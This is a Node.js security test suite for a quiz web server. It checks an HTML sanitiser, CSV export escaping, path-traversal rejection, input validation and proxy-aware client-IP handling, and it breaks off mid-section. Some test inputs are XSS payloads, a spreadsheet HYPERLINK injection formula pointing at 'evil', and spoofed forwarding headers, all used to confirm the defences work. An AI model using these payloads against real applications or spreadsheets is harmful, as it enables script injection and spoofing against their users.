// Security test suite for omegaquiz.
// Spawns the server in-process on a random port, then exercises each patched
// finding from the OWASP review. Prints one line per assertion + a final tally.
//
// Run with: node test/security.test.js
//
// Each test must be self-contained (any cookies / state it sets up is its own
// problem). Tests assert against the LIVE server, not mocks, because the bugs
// we're testing for are integration-level.

const http = require('http');
const path = require('path');
const WebSocket = require('ws');
// fs/os are required below where DATA_DIR is created.

// Force a deterministic env for the server under test.
process.env.HOST_TOKEN  = 'test-host-token-' + Math.random().toString(36).slice(2);
process.env.ADMIN_TOKEN = 'test-admin-token-' + Math.random().toString(36).slice(2);
process.env.NODE_ENV    = 'test';
process.env.PORT        = '0';
process.env.SAMPLE_PACKS_URL = 'https://samples.test/manifest.json';
// Every in-process player joins from 127.0.0.1, and the suite creates a few
// hundred players, so lift the per-address new-player cap (default 150 per
// 10 minutes). followUpHardeningTests fills it deliberately.
process.env.JOINS_PER_ADDRESS_MAX = '5000';
// Pin the proxy policy the assertions assume: auto-detect, one hop, and never
// "on Fly" — getClientIp only honours Fly-Client-IP on a Fly Machine, and the
// spoofing tests below prove the header is ignored everywhere else.
delete process.env.TRUST_PROXY;
delete process.env.FLY_APP_NAME;
delete process.env.FLY_MACHINE_ID;
delete process.env.FLY_ALLOC_ID;
// Use a per-run DATA_DIR so we don't clobber any real config.json
const fs = require('fs');
const os = require('os');
process.env.DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'omegaquiz-test-'));

const srv = require('../server.js');
const { app, server, sanitizeQuestionHtml, sanitizeQuestionImage, csvField, tokensEqual, packCookie, createSession, validateBranding, loadBranding, CONFIG_PATH, mintMagicToken, consumeMagicToken, parsePublicBaseUrl, getPublicBaseUrl, validateTheme, DEFAULT_THEME, DEFAULT_CONSENT_TEXT, parseCsv, stringifyCsv, questionsToCsv, questionsFromCsv, loadQuestionsFromDisk, QUESTIONS_PATH, fetchJsonSafe, loadBundledSampleJson, parseStartupArgs, parseSeedBody, normalizeQuestionBank, loadDotenv, brandingFromEnv, gracefulShutdown, recordJoinFailure, isJoinBlocked, clearJoinFailures, JOIN_FAILURE_MAX, recordLoginFailure, isBlocked, clearLoginFailures, LOGIN_FAILURE_MAX, getClientIp, forwardedIpFromRight, TRUST_PROXY_POLICY, isCloudflareEdgeIp, isPrivateOrLoopbackIp, ipMatchesCidr, normalizeIp, parseCookies, isSafeNext, pruneExpiredState, inMemoryStateSizes, getSession, SESSION_TTL_MS, LOGIN_BLOCK_MS, LOGIN_WINDOW_MS, JOIN_BLOCK_MS, JOIN_WINDOW_MS, MAGIC_TTL_MS, parseReconnectWindowSeconds, reconnectRemainingMs, isWithinReconnectWindow, PLAYER_RECONNECT_WINDOW_MS, bundledSamplesAvailable } = srv;

// ----------------------------------------------------------------------------
// Tiny test runner
// ----------------------------------------------------------------------------
let pass = 0, fail = 0;
const failures = [];

function ok(cond, name, detail) {
  if (cond) { pass++; console.log('  \x1b[32m✓\x1b[0m ' + name); }
  else      { fail++; failures.push({ name, detail }); console.log('  \x1b[31m✗\x1b[0m ' + name + (detail ? '\n      ' + detail : '')); }
}
function section(name) { console.log('\n\x1b[1m' + name + '\x1b[0m'); }

// ----------------------------------------------------------------------------
// HTTP / WS helpers against the test server
// ----------------------------------------------------------------------------
function getPort() { return server.address().port; }

function request(method, urlPath, { headers = {}, body = null, followRedirect = false } = {}) {
  return new Promise((resolve, reject) => {
    const opts = {
      hostname: '127.0.0.1', port: getPort(), method, path: urlPath, headers: { ...headers }
    };
    if (body !== null && body !== undefined) {
      opts.headers['Content-Length'] = Buffer.byteLength(body);
    }
    const req = http.request(opts, res => {
      const chunks = [];
      res.on('data', c => chunks.push(c));
      res.on('end', () => {
        const buf = Buffer.concat(chunks);
        const result = { status: res.statusCode, headers: res.headers, body: buf.toString('utf8'), buffer: buf, setCookie: res.headers['set-cookie'] || [] };
        if (followRedirect && (res.statusCode === 301 || res.statusCode === 302) && res.headers.location) {
          // pick up cookies from this hop before following
          const carry = { ...headers };
          const c = (res.headers['set-cookie'] || []).map(s => s.split(';')[0]).join('; ');
          if (c) carry.cookie = (headers.cookie ? headers.cookie + '; ' : '') + c;
          request(method === 'POST' ? 'GET' : method, res.headers.location, { headers: carry, followRedirect: false }).then(resolve, reject);
        } else {
          resolve(result);
        }
      });
    });
    req.on('error', reject);
    if (body !== null && body !== undefined) req.write(body);
    req.end();
  });
}

function loginAs(role, token) {
  const body = `role=${encodeURIComponent(role)}&token=${encodeURIComponent(token)}&next=${encodeURIComponent('/' + role)}`;
  return request('POST', '/auth/login', {
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body
  }).then(res => {
    const sessCookie = (res.setCookie || []).map(s => s.split(';')[0]).find(s => s.startsWith('omegaquiz_sess='));
    return { res, cookie: sessCookie || null };
  });
}

function openWs({ cookie, headers = {} } = {}) {
  return new Promise((resolve, reject) => {
    const wsHeaders = { ...headers };
    if (cookie) wsHeaders.Cookie = cookie;
    const ws = new WebSocket('ws://127.0.0.1:' + getPort(), {
      headers: wsHeaders
    });
    ws.on('open', () => resolve(ws));
    ws.on('error', reject);
  });
}
function waitMessage(ws, predicate, timeout = 2000) {
  return new Promise((resolve, reject) => {
    const t = setTimeout(() => { ws.off('message', onMsg); reject(new Error('timeout waiting for message')); }, timeout);
    function onMsg(raw) {
      let msg; try { msg = JSON.parse(raw); } catch { return; }
      if (predicate(msg)) { clearTimeout(t); ws.off('message', onMsg); resolve(msg); }
    }
    ws.on('message', onMsg);
  });
}

// ----------------------------------------------------------------------------
// Unit-level pure-function tests
// ----------------------------------------------------------------------------
function unitTests() {
  section('Unit: helpers');

  ok(tokensEqual('abc', 'abc') === true, 'tokensEqual: equal strings');
  ok(tokensEqual('abc', 'abd') === false, 'tokensEqual: different strings');
  ok(tokensEqual('abc', 'ab')  === false, 'tokensEqual: different lengths');
  ok(tokensEqual(123, '123') === false, 'tokensEqual: non-string rejected');

  // A03-1 sanitiser
  ok(sanitizeQuestionHtml('<script>alert(1)</script>') === '&lt;script&gt;alert(1)&lt;/script&gt;', 'sanitizer: <script> is neutralised');
  ok(sanitizeQuestionHtml('<img src=x onerror=alert(1)>') === '&lt;img src=x onerror=alert(1)&gt;', 'sanitizer: <img onerror> neutralised');
  ok(sanitizeQuestionHtml('<em>real</em>') === '<em>real</em>', 'sanitizer: <em> allowlisted');
  ok(sanitizeQuestionHtml('<span class="mono">code</span>') === '<span class="mono">code</span>', 'sanitizer: <span class="mono"> allowlisted');
  ok(sanitizeQuestionHtml('plain & < > " text') === 'plain &amp; &lt; &gt; &quot; text', 'sanitizer: escapes metacharacters');
  ok(sanitizeQuestionHtml('<svg onload=alert(1)>') === '&lt;svg onload=alert(1)&gt;', 'sanitizer: <svg onload> neutralised');
  ok(sanitizeQuestionHtml('<span class="evil">x</span>').indexOf('class="evil"') === -1, 'sanitizer: non-mono span class stripped');

  // Idempotency: re-sanitising a sanitised value must not accumulate escape layers.
  const apos = sanitizeQuestionHtml("It's a test");
  ok(apos === 'It&#39;s a test', 'sanitizer: apostrophe encoded once');
  ok(sanitizeQuestionHtml(apos) === apos, 'sanitizer: idempotent on apostrophe');
  const amp = sanitizeQuestionHtml('A & B');
  ok(amp === 'A &amp; B', 'sanitizer: ampersand encoded once');
  ok(sanitizeQuestionHtml(amp) === amp, 'sanitizer: idempotent on ampersand');
  const tag = sanitizeQuestionHtml('<span class="mono">code</span>');
  ok(sanitizeQuestionHtml(tag) === tag, 'sanitizer: idempotent on allowed tags');
  const mix = sanitizeQuestionHtml('A & B with <em>x</em> & "quotes"');
  ok(sanitizeQuestionHtml(mix) === mix, 'sanitizer: idempotent on mixed content');

  // A03-2 CSV escape
  ok(csvField('=HYPERLINK("http://evil","x")').startsWith('"\'='), 'csvField: leading = is escaped with apostrophe');
  ok(csvField('@SUM(1)').startsWith('"\'@'), 'csvField: leading @ is escaped');
  ok(csvField('+1234567890').startsWith('"\'+'), 'csvField: leading + is escaped');
  ok(csvField('Alex Chen') === '"Alex Chen"', 'csvField: normal value untouched');
  ok(csvField('she said "hi"').includes('""hi""'), 'csvField: internal quotes doubled');

  const bundledManifest = loadBundledSampleJson('bundled:samples/manifest.json');
  ok(Array.isArray(bundledManifest.packs) && bundledManifest.packs.length >= 1, 'bundled sample manifest loads');
  ok(bundledManifest.packs.every(p => /^bundled:samples\/[A-Za-z0-9._-]+\.json$/.test(p.url)), 'bundled manifest points at bundled pack URLs');
  const bundledPack = loadBundledSampleJson(bundledManifest.packs[0].url);
  ok(Array.isArray(bundledPack.main) && bundledPack.main.length > 0, 'bundled sample pack loads questions');
  let bundledRejected = false;
  try { loadBundledSampleJson('bundled:samples/../package.json'); } catch { bundledRejected = true; }
  ok(bundledRejected, 'bundled sample loader rejects path traversal');
  ok(bundledSamplesAvailable() === true, 'bundled samples directory detected on disk');
  let missingMsg = '';
  try { loadBundledSampleJson('bundled:samples/does-not-exist.json'); } catch (e) { missingMsg = e.message; }
  ok(/missing from this deployment/.test(missingMsg) && !/ENOENT/.test(missingMsg), 'missing bundled sample reports a deployment problem, not a raw ENOENT');

  section('Unit: question-bank validation');
  const goodQuestion = { q: 'Valid?', options: ['A','B','C','D'], correct: 0, lesson: 'Because.' };
  const validBank = normalizeQuestionBank({
    main: [goodQuestion],
    bonus: [{ ...goodQuestion, q: 'Bonus?', correct: 1 }]
  }, { label: 'test bank', requireMain: true });
  ok(validBank.main.length === 1 && validBank.bonus.length === 1, 'normalizeQuestionBank accepts a valid main + bonus bank');

  let bankRejected = false;
  try { normalizeQuestionBank({ main: [{ ...goodQuestion, options: ['A','B','C'] }], bonus: [] }, { label: 'bad bank', requireMain: true }); }
  catch (e) { bankRejected = /4 options/.test(e.message); }
  ok(bankRejected, 'normalizeQuestionBank rejects missing options');

  bankRejected = false;
  try { normalizeQuestionBank({ main: [{ ...goodQuestion, correct: 9 }], bonus: [] }, { label: 'bad bank', requireMain: true }); }
  catch (e) { bankRejected = /correct/.test(e.message); }
  ok(bankRejected, 'normalizeQuestionBank rejects invalid correct index');

  bankRejected = false;
  try { normalizeQuestionBank({ main: [], bonus: [] }, { label: 'bad bank', requireMain: true }); }
  catch (e) { bankRejected = /at least one main/.test(e.message); }
  ok(bankRejected, 'normalizeQuestionBank rejects an empty main bank when required');

  bankRejected = false;
  try { normalizeQuestionBank({ main: [goodQuestion], bonus: [{ ...goodQuestion, q: '' }] }, { label: 'bad bank', requireMain: true }); }
  catch (e) { bankRejected = /bonus question 1/.test(e.message) && /non-empty q/.test(e.message); }
  ok(bankRejected, 'normalizeQuestionBank rejects malformed bonus rows');

  section('Unit: reverse-proxy aware client IP detection');
  const fakeReq = (remoteAddress, headers = {}) => ({ socket: { remoteAddress }, headers });
  const CF_EDGE = '173.245.48.1';
  const onFly   = { ...TRUST_PROXY_POLICY, onFly: true };
  const hops2   = { ...TRUST_PROXY_POLICY, hops: 2 };
  const always  = { ...TRUST_PROXY_POLICY, mode: 'always' };
  const never   = { ...TRUST_PROXY_POLICY, mode: 'never' };
  ok(TRUST_PROXY_POLICY.mode === 'auto' && TRUST_PROXY_POLICY.hops === 1 && TRUST_PROXY_POLICY.onFly === false, 'harness policy is TRUST_PROXY=auto, one hop, not on Fly');
  ok(normalizeIp('::ffff:127.0.0.1') === '127.0.0.1', 'normalizeIp unwraps IPv4-mapped IPv6');
  ok(isCloudflareEdgeIp(CF_EDGE) === true, 'Cloudflare IPv4 edge range is recognised');
  ok(isCloudflareEdgeIp('2606:4700::1') === true, 'Cloudflare IPv6 edge range is recognised');
  ok(isCloudflareEdgeIp('127.0.0.1') === false, 'localhost is not treated as a Cloudflare edge');
  ok(ipMatchesCidr(CF_EDGE, '173.245.48.0/20') === true, 'ipMatchesCidr handles IPv4 ranges');
  // forwardedIpFromRight is the walker behind every header read (v1.1.2).
  ok(forwardedIpFromRight('203.0.113.9') === '203.0.113.9', 'forwardedIpFromRight: single entry');
  ok(forwardedIpFromRight('6.6.6.6, 203.0.113.9') === '203.0.113.9', 'forwardedIpFromRight: rightmost entry wins with one hop');
  ok(forwardedIpFromRight('203.0.113.9,203.0.113.10') === '203.0.113.10', 'forwardedIpFromRight: comma without spaces');
  ok(forwardedIpFromRight('6.6.6.6, 203.0.113.9, 173.245.48.1', 2) === '203.0.113.9', 'forwardedIpFromRight: two hops → second entry from the right');
  ok(forwardedIpFromRight('203.0.113.9', 3) === '203.0.113.9', 'forwardedIpFromRight: list shorter than the hop count clamps to its leftmost entry');
  ok(forwardedIpFromRight('6.6.6.6, not-an-ip') === '', 'forwardedIpFromRight: non-IP in the trusted slot is rejected, not skipped over');
  ok(forwardedIpFromRight(' 203.0.113.9 ,') === '203.0.113.9', 'forwardedIpFromRight: whitespace and a trailing comma are tolerated');
  ok(forwardedIpFromRight('::ffff:203.0.113.9') === '203.0.113.9', 'forwardedIpFromRight: IPv4-mapped entries are normalised');
  ok(forwardedIpFromRight(['6.6.6.6', '203.0.113.9']) === '203.0.113.9', 'forwardedIpFromRight: array-valued header is joined in order');
  ok(forwardedIpFromRight(undefined) === '' && forwardedIpFromRight('') === '' && forwardedIpFromRight(', ,') === '', 'forwardedIpFromRight: missing / empty header → empty string');
  // Cloudflare edge peer → CF-Connecting-IP wins; X-Forwarded-For is read from the right.
  ok(getClientIp(fakeReq(CF_EDGE, { 'cf-connecting-ip': '203.0.113.7' })) === '203.0.113.7', 'Cloudflare peer: CF-Connecting-IP is trusted');
  ok(getClientIp(fakeReq(CF_EDGE, { 'cf-connecting-ip': '203.0.113.7', 'x-forwarded-for': '6.6.6.6, 203.0.113.7' })) === '203.0.113.7', 'Cloudflare peer: CF-Connecting-IP outranks X-Forwarded-For');
  ok(getClientIp(fakeReq(CF_EDGE, { 'x-forwarded-for': '198.51.100.10' })) === '198.51.100.10', 'Cloudflare peer: X-Forwarded-For fallback when CF-Connecting-IP is absent');
  ok(getClientIp(fakeReq(CF_EDGE, { 'x-forwarded-for': '6.6.6.6, 198.51.100.10' })) === '198.51.100.10', 'Cloudflare peer: client-supplied leading XFF entry is ignored');
  // F3 (v1.1.1): non-CF reverse proxies (Railway / Render / Fly / Docker / nginx
  // on localhost) appear to us as loopback / RFC1918 / 100.64-CGN sockets. We
  // trust X-Forwarded-For in those cases — otherwise every visitor would share
  // the proxy's IP and per-IP rate limits would collapse.
  ok(isPrivateOrLoopbackIp('127.0.0.1') === true, 'isPrivateOrLoopbackIp: 127.0.0.1');
  ok(isPrivateOrLoopbackIp('10.0.0.5') === true, 'isPrivateOrLoopbackIp: 10/8');
  ok(isPrivateOrLoopbackIp('172.16.5.5') === true, 'isPrivateOrLoopbackIp: 172.16/12');
  ok(isPrivateOrLoopbackIp('192.168.1.1') === true, 'isPrivateOrLoopbackIp: 192.168/16');
  ok(isPrivateOrLoopbackIp('100.64.0.1') === true, 'isPrivateOrLoopbackIp: 100.64/10 CGN (Railway-shape)');
  ok(isPrivateOrLoopbackIp('169.254.0.1') === true, 'isPrivateOrLoopbackIp: 169.254/16 link-local');
  ok(isPrivateOrLoopbackIp('8.8.8.8') === false, 'isPrivateOrLoopbackIp: public IPv4 rejected');
  ok(isPrivateOrLoopbackIp('::1') === true, 'isPrivateOrLoopbackIp: IPv6 loopback');
  ok(isPrivateOrLoopbackIp('fd00::1') === true, 'isPrivateOrLoopbackIp: IPv6 ULA fc00::/7');
  ok(isPrivateOrLoopbackIp('fe80::1') === true, 'isPrivateOrLoopbackIp: IPv6 link-local fe80::/10');
  ok(isPrivateOrLoopbackIp('2606:4700::1') === false, 'isPrivateOrLoopbackIp: public IPv6 rejected');
  ok(getClientIp(fakeReq('127.0.0.1', { 'x-forwarded-for': '203.0.113.9' })) === '203.0.113.9', 'loopback peer (local proxy) → trust XFF');
  ok(getClientIp(fakeReq('100.64.0.1', { 'x-forwarded-for': '203.0.113.9' })) === '203.0.113.9', 'CGN peer (Railway-shape) → trust XFF');
  ok(getClientIp(fakeReq('8.8.8.8', { 'x-forwarded-for': '203.0.113.9' })) === '8.8.8.8', 'public-IP peer → DO NOT trust XFF (direct client cannot spoof)');
  ok(getClientIp(fakeReq('127.0.0.1', {})) === '127.0.0.1', 'no XFF → socket IP returned even from loopback');
  ok(getClientIp(fakeReq('::ffff:127.0.0.1', { 'x-forwarded-for': '203.0.113.9' })) === '203.0.113.9', 'IPv4-mapped loopback peer is recognised as a proxy peer');
  // F3 follow-up (v1.1.2): appending proxies (Fly, nginx, Cloudflare, Render,
  // Railway) leave the FIRST X-Forwarded-For entry under client control, so
  // the entry written by the trusted proxy — the rightmost one — is the client.
  ok(getClientIp(fakeReq('172.16.0.2', { 'x-forwarded-for': '6.6.6.6, 203.0.113.9' })) === '203.0.113.9', 'private peer: client-supplied leading XFF entry is ignored, proxy-appended entry wins');
  ok(getClientIp(fakeReq('172.16.0.2', { 'x-forwarded-for': '1.1.1.1, 2.2.2.2, 3.3.3.3, 203.0.113.9' })) === '203.0.113.9', 'private peer: any number of client-supplied entries are ignored');
  ok(getClientIp(fakeReq('172.16.0.2', { 'x-forwarded-for': '203.0.113.9, junk' })) === '172.16.0.2', 'private peer: non-IP in the trusted slot falls back to the socket peer, never to a client entry');
  ok(getClientIp(fakeReq('172.16.0.2', { 'x-forwarded-for': '6.6.6.6, 203.0.113.9, 173.245.48.1' }), hops2) === '203.0.113.9', 'TRUST_PROXY=2 (Cloudflare → Fly): second entry from the right is the client');
  ok(getClientIp(fakeReq('172.16.0.2', { 'x-forwarded-for': '203.0.113.9' }), hops2) === '203.0.113.9', 'TRUST_PROXY=2 with a single entry clamps to it');
  // Fly-Client-IP: written by Fly Proxy on Fly, an opaque client string anywhere else.
  ok(getClientIp(fakeReq('172.16.0.2', { 'fly-client-ip': '203.0.113.5', 'x-forwarded-for': '6.6.6.6, 203.0.113.5' }), onFly) === '203.0.113.5', 'on Fly: Fly-Client-IP wins');
  ok(getClientIp(fakeReq('fdaa:0:1::3', { 'fly-client-ip': '203.0.113.5' }), onFly) === '203.0.113.5', 'on Fly: 6PN (fdaa::/16 ULA) peer is a proxy peer and Fly-Client-IP is honoured without XFF');
  ok(getClientIp(fakeReq('172.16.0.2', { 'fly-client-ip': '6.6.6.6', 'x-forwarded-for': '203.0.113.9' })) === '203.0.113.9', 'not on Fly: client-supplied Fly-Client-IP is ignored');
  ok(getClientIp(fakeReq('172.16.0.2', { 'fly-client-ip': '173.245.48.1', 'x-forwarded-for': '6.6.6.6, 203.0.113.9, 173.245.48.1' }), { ...onFly, hops: 2 }) === '203.0.113.9', 'on Fly with TRUST_PROXY=2: Fly-Client-IP names the proxy in front of Fly, so XFF hop-walking is used instead');
  ok(getClientIp(fakeReq('8.8.8.8', { 'fly-client-ip': '203.0.113.5' }), onFly) === '8.8.8.8', 'on Fly: public-IP peer (bypassed the proxy) → Fly-Client-IP ignored');
  ok(getClientIp(fakeReq('172.16.0.2', { 'fly-client-ip': 'nope', 'x-forwarded-for': '203.0.113.9' }), onFly) === '203.0.113.9', 'on Fly: malformed Fly-Client-IP falls through to XFF');
  // CF-Connecting-IP only counts when the peer really is Cloudflare.
  ok(getClientIp(fakeReq('172.16.0.2', { 'cf-connecting-ip': '6.6.6.6', 'x-forwarded-for': '203.0.113.9' })) === '203.0.113.9', 'private (non-Cloudflare) peer: client-supplied CF-Connecting-IP is ignored');
  ok(getClientIp(fakeReq('127.0.0.1', { 'cf-connecting-ip': '6.6.6.6' })) === '127.0.0.1', 'loopback peer with only CF-Connecting-IP → socket peer');
  ok(getClientIp(fakeReq('8.8.8.8', { 'cf-connecting-ip': '6.6.6.6', 'x-forwarded-for': '6.6.6.6', 'fly-client-ip': '6.6.6.6' })) === '8.8.8.8', 'public peer: no header is trusted at all');
  ok(getClientIp(fakeReq('8.8.8.8', { 'cf-connecting-ip': '203.0.113.7' }), always) === '203.0.113.7', 'TRUST_PROXY=always: CF-Connecting-IP honoured from any peer (operator opt-in)');
  ok(getClientIp(fakeReq('8.8.8.8', { 'x-forwarded-for': '6.6.6.6, 203.0.113.9' }), always) === '203.0.113.9', 'TRUST_PROXY=always: XFF is still read from the right');
  ok(getClientIp(fakeReq('127.0.0.1', { 'x-forwarded-for': '203.0.113.9', 'cf-connecting-ip': '6.6.6.6', 'fly-client-ip': '6.6.6.6' }), never) === '127.0.0.1', 'TRUST_PROXY=never: every header ignored');

  section('Unit: player reconnect window');
  ok(parseReconnectWindowSeconds(undefined) === 300, 'reconnect window: missing env defaults to 300s');
  ok(parseReconnectWindowSeconds('not-a-number') === 300, 'reconnect window: invalid env defaults to 300s');
  ok(parseReconnectWindowSeconds('10') === 30, 'reconnect window: values below 30s clamp up');
  ok(parseReconnectWindowSeconds('120') === 120, 'reconnect window: valid value passes through');
  ok(parseReconnectWindowSeconds('1200') === 900, 'reconnect window: values above 900s clamp down');
  ok(PLAYER_RECONNECT_WINDOW_MS === 300000, 'reconnect window: default runtime window is 5 minutes');
  ok(reconnectRemainingMs({}, 1000) === 0, 'reconnectRemainingMs: no disconnectedAt returns 0');
  ok(reconnectRemainingMs({ disconnectedAt: 1000 }, 61_000) === 240_000, 'reconnectRemainingMs: 60s elapsed leaves 240s');
  ok(reconnectRemainingMs({ disconnectedAt: 1000 }, 361_000) === 0, 'reconnectRemainingMs: expired window returns 0');
  ok(isWithinReconnectWindow({ disconnectedAt: 1000 }, 241_000) === true, 'isWithinReconnectWindow: 4 minutes is still reconnectable');
  ok(isWithinReconnectWindow({ disconnectedAt: 1000 }, 361_000) === false, 'isWithinReconnectWindow: 6 minutes is expired');

  section('Unit: parseStartupArgs (seed URL CLI flag)');
  // argv[0] and argv[1] are node + script — parseStartupArgs starts at index 2.
  const noFlag = parseStartupArgs(['node','server.js']);
  ok(noFlag.seedUrl === '', 'no flag → empty seedUrl');
  const shortFlag = parseStartupArgs(['node','server.js','-u','https://example.com/q.json']);
  ok(shortFlag.seedUrl === 'https://example.com/q.json', '-u <URL> parsed');
  const longFlag = parseStartupArgs(['node','server.js','--seed-url','https://example.com/q.csv']);
  ok(longFlag.seedUrl === 'https://example.com/q.csv', '--seed-url <URL> parsed');
  const eqForm = parseStartupArgs(['node','server.js','--seed-url=https://example.com/x.json']);
  ok(eqForm.seedUrl === 'https://example.com/x.json', '--seed-url=URL parsed');
  const aliasUrl = parseStartupArgs(['node','server.js','--url','https://example.com/y.json']);
  ok(aliasUrl.seedUrl === 'https://example.com/y.json', '--url alias accepted');
  // Env-var fallback. Save + restore around the test so we don't leak.
  const saved = process.env.QUESTIONS_SEED_URL;
  process.env.QUESTIONS_SEED_URL = 'https://envvar.example.com/p.json';
  const envOnly = parseStartupArgs(['node','server.js']);
  ok(envOnly.seedUrl === 'https://envvar.example.com/p.json', 'env var fallback when flag absent');
  const flagWinsOverEnv = parseStartupArgs(['node','server.js','-u','https://cli.example.com/p.json']);
  ok(flagWinsOverEnv.seedUrl === 'https://cli.example.com/p.json', 'CLI flag wins over env var');
  if (saved === undefined) delete process.env.QUESTIONS_SEED_URL;
  else process.env.QUESTIONS_SEED_URL = saved;
  const helpFlag = parseStartupArgs(['node','server.js','--help']);
  ok(helpFlag.help === true, '--help recognised');

  section('Unit: parseSeedBody (JSON + CSV detection)');
  // JSON path — main + bonus arrays.
  const jsonBody = JSON.stringify({
    main:  [{ q: 'A?', options: ['x','y','z','w'], correct: 0, lesson: 'L' }],
    bonus: [{ q: 'B?', options: ['x','y','z','w'], correct: 1, lesson: 'L' }]
  });
  const fromJsonCt = parseSeedBody(jsonBody, 'application/json; charset=utf-8', 'https://x/pack');
  ok(fromJsonCt.format === 'json' && fromJsonCt.main.length === 1 && fromJsonCt.bonus.length === 1, 'parseSeedBody: JSON via Content-Type');
  const fromJsonExt = parseSeedBody(jsonBody, '', 'https://x/pack.json');
  ok(fromJsonExt.format === 'json', 'parseSeedBody: JSON via .json extension');
  // "questions" alias for "main".
  const aliased = parseSeedBody(JSON.stringify({ questions: [{ q: 'A?', options: ['x','y','z','w'], correct: 0, lesson: 'L' }] }), 'application/json', 'https://x/p');
  ok(aliased.main.length === 1 && aliased.bonus.length === 0, 'parseSeedBody: "questions" key alias accepted');
  // CSV path — build with questionsToCsv so the header always matches the
  // shape the parser expects (kept stable via CSV_HEADERS export).
  const csv = questionsToCsv(
    [{ q: 'Cap of FR?', options: ['Paris','Lyon','Nice','Lille'], correct: 0, lesson: 'Paris is the capital.' }],
    []
  );
  const fromCsv = parseSeedBody(csv, 'text/csv', 'https://x/pack.csv');
  ok(fromCsv.format === 'csv' && fromCsv.main.length === 1, 'parseSeedBody: CSV via Content-Type');
  // Ambiguous CT but .csv extension — should treat as CSV.
  const fromCsvExt = parseSeedBody(csv, 'application/octet-stream', 'https://x/anon.csv');
  ok(fromCsvExt.main.length === 1, 'parseSeedBody: CSV via .csv extension');
  // Garbage that isn't valid JSON OR CSV → throws.
  let seedThrew = false;
  try { parseSeedBody('not-a-question-bank', '', 'https://x/whatever.txt'); }
  catch { seedThrew = true; }
  ok(seedThrew, 'parseSeedBody: unusable body throws');

  seedThrew = false;
  try {
    parseSeedBody(JSON.stringify({ main: [{ q: 'Bad?', options: ['a','b','c'], correct: 0, lesson: 'L' }] }), 'application/json', 'https://x/bad.json');
  } catch { seedThrew = true; }
  ok(seedThrew, 'parseSeedBody: JSON seed with malformed question throws');

  seedThrew = false;
  try { parseSeedBody(JSON.stringify({ main: [], bonus: [] }), 'application/json', 'https://x/empty.json'); }
  catch { seedThrew = true; }
  ok(seedThrew, 'parseSeedBody: JSON seed with empty main bank throws');

  section('Unit: loadDotenv (.env parser)');
  // Write a temp .env, point loadDotenv at it, check it lands in process.env.
  const tmpEnvPath = path.join(os.tmpdir(), 'cq-test-' + Date.now() + '.env');
  fs.writeFileSync(tmpEnvPath, [
    '# A comment line',
    '',
    'CQTEST_PLAIN=hello',
    '  CQTEST_INDENTED  =  spaces-trimmed  ',
    'CQTEST_QUOTED_DBL="value with spaces"',
    "CQTEST_QUOTED_SGL='single-quoted'",
    'CQTEST_INLINE_COMMENT=foo # this is a comment',
    'CQTEST_QUOTED_HASH="https://x.example.com/#frag"',
    'export CQTEST_EXPORTED=bar',
    'CQTEST_PRESET=should-not-overwrite',
    'malformed line without equals',
    ''
  ].join('\n'));
  // Pre-set this one to prove "process env wins" over .env values.
  process.env.CQTEST_PRESET = 'pre-existing-value';
  delete process.env.CQTEST_PLAIN;
  delete process.env.CQTEST_INDENTED;
  delete process.env.CQTEST_QUOTED_DBL;
  delete process.env.CQTEST_QUOTED_SGL;
  delete process.env.CQTEST_INLINE_COMMENT;
  delete process.env.CQTEST_QUOTED_HASH;
  delete process.env.CQTEST_EXPORTED;
  const dotResult = loadDotenv(tmpEnvPath);
  ok(dotResult.loaded === true, 'loadDotenv: returned loaded=true for existing file');
  ok(dotResult.count >= 7, 'loadDotenv: count reflects parsed keys');
  ok(process.env.CQTEST_PLAIN === 'hello', 'loadDotenv: KEY=value');
  ok(process.env.CQTEST_INDENTED === 'spaces-trimmed', 'loadDotenv: whitespace trimmed around key + value');
  ok(process.env.CQTEST_QUOTED_DBL === 'value with spaces', 'loadDotenv: double-quoted value stripped of quotes');
  ok(process.env.CQTEST_QUOTED_SGL === 'single-quoted', 'loadDotenv: single-quoted value');
  ok(process.env.CQTEST_INLINE_COMMENT === 'foo', 'loadDotenv: inline # comment stripped from unquoted value');
  ok(process.env.CQTEST_QUOTED_HASH === 'https://x.example.com/#frag', 'loadDotenv: # inside quotes NOT treated as comment');
  ok(process.env.CQTEST_EXPORTED === 'bar', 'loadDotenv: "export KEY=value" syntax accepted');
  ok(process.env.CQTEST_PRESET === 'pre-existing-value', 'loadDotenv: pre-existing process env value NOT overwritten');
  // Cleanup
  fs.unlinkSync(tmpEnvPath);
  for (const k of ['CQTEST_PLAIN','CQTEST_INDENTED','CQTEST_QUOTED_DBL','CQTEST_QUOTED_SGL','CQTEST_INLINE_COMMENT','CQTEST_QUOTED_HASH','CQTEST_EXPORTED','CQTEST_PRESET']) delete process.env[k];
  // Missing file → returns loaded=false, no throw.
  const missing = loadDotenv('/definitely/not/a/real/path/cq-no-such.env');
  ok(missing.loaded === false, 'loadDotenv: missing file returns loaded=false (no throw)');

  section('Unit: brandingFromEnv (admin defaults via env vars)');
  // Snapshot all env keys we touch so we can restore them at the end.
  const envSnapshot = {};
  const envKeys = ['COMPANY_NAME','COMPANY_DOMAIN','RESTRICT_DOMAIN','TAGLINE','QUIZ_TITLE','QUIZ_CATEGORY','LEVEL_STYLE','SHOW_NAMES_AT_END','ANSWER_LOCK_MODE','ELIMINATED_CAN_ANSWER','LIFELINE_REFILL','THEME_GOLD','THEME_RED'];
  for (const k of envKeys) envSnapshot[k] = process.env[k];

  // All unset → fall back to DEFAULT_BRANDING shape.
  for (const k of envKeys) delete process.env[k];
  const empty = brandingFromEnv();
  ok(empty.companyName === '' && empty.quizTitle === 'Omega Quiz', 'brandingFromEnv: empty env → defaults');
  ok(empty.lifelineRefill === 'never' && empty.levelStyle === 'money', 'brandingFromEnv: enum defaults');
  ok(empty.theme && empty.theme.gold === DEFAULT_THEME.gold, 'brandingFromEnv: theme defaults');

  // Strings + truthy/falsy booleans.
  process.env.COMPANY_NAME = 'Acme Co';
  process.env.COMPANY_DOMAIN = 'acme.com';
  process.env.RESTRICT_DOMAIN = 'yes';
  process.env.TAGLINE = 'Quarterly drill';
  process.env.QUIZ_TITLE = 'Phishing Edition';
  process.env.QUIZ_CATEGORY = 'cyber-train';
  process.env.LEVEL_STYLE = 'levels';
  process.env.SHOW_NAMES_AT_END = 'false';
  process.env.ANSWER_LOCK_MODE = 'confirm';
  process.env.ELIMINATED_CAN_ANSWER = '1';
  process.env.LIFELINE_REFILL = 'each-question';
  process.env.THEME_GOLD = '#ff8800';
